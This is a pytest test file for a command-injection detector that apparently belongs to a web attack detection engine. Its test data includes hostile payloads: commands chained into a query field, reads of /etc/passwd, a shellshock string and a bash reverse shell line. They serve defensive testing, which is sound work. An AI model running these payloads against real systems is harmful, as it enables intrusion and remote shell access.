from datetime import UTC, datetime
import os
import subprocess

import pytest

from engine.core.context import RequestContext
from engine.core.detection import AttackCategory, Severity
from engine.detectors.command_injection import CommandInjectionDetector


def _ctx(
    *,
    path: str = "/",
    query: dict[str, str] | None = None,
    headers: dict[str, str] | None = None,
    body: str = "",
) -> RequestContext:
    return RequestContext(
        source_ip="127.0.0.1",
        method="GET",
        path=path,
        query_params=query or {},
        headers=headers or {"host": "localhost"},
        body=body,
        timestamp=datetime.now(UTC),
        request_id="req-cmd",
    )


@pytest.mark.parametrize(
    "payload",
    [
        "1; id",
        "1 && whoami",
        "1 || cat /etc/passwd",
        "1 | ls -la",
        "`whoami`",
        "$(id)",
        "%3Bid",
        "%253Bid",
        "/bin/sh -c id",
        "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1",
        "() { :;}; echo hi",
        "cat$IFS/etc/passwd",
    ],
)
def test_command_injection_detected(payload: str):
    detector = CommandInjectionDetector()
    results = detector.analyze(_ctx(query={"cmd": payload}))

    assert results
    assert all(r.category == AttackCategory.COMMAND_INJECTION for r in results)
    assert all(r.severity == Severity.HIGH for r in results)
    assert all(0.0 < r.confidence <= 0.9 for r in results)


@pytest.mark.parametrize(
    "query",
    [
        {"pw": "P@ss;word"},
        {"pair": "Tom && Jerry"},
        {"id": "3"},
        {"q": "id=3"},
        {"page": "catalog"},
        {"comment": "/* multi-line\ncomment; nothing here */"},
        {"q": "select a laptop"},
        {"empty": ""},
    ],
)
def test_benign_inputs_not_flagged(query: dict[str, str]):
    detector = CommandInjectionDetector()
    assert detector.analyze(_ctx(query=query)) == []


def test_never_executes_commands(monkeypatch: pytest.MonkeyPatch):
    def _forbid(*args, **kwargs):
        raise AssertionError("Command execution must never be called")

    monkeypatch.setattr(os, "system", _forbid)
    monkeypatch.setattr(subprocess, "run", _forbid)
    monkeypatch.setattr(subprocess, "Popen", _forbid)

    detector = CommandInjectionDetector()
    results = detector.analyze(_ctx(query={"cmd": "; whoami && id"}))
    assert results


def test_huge_input_handled_safely():
    detector = CommandInjectionDetector()
    assert detector.analyze(_ctx(query={"q": "x" * 50_000})) == []
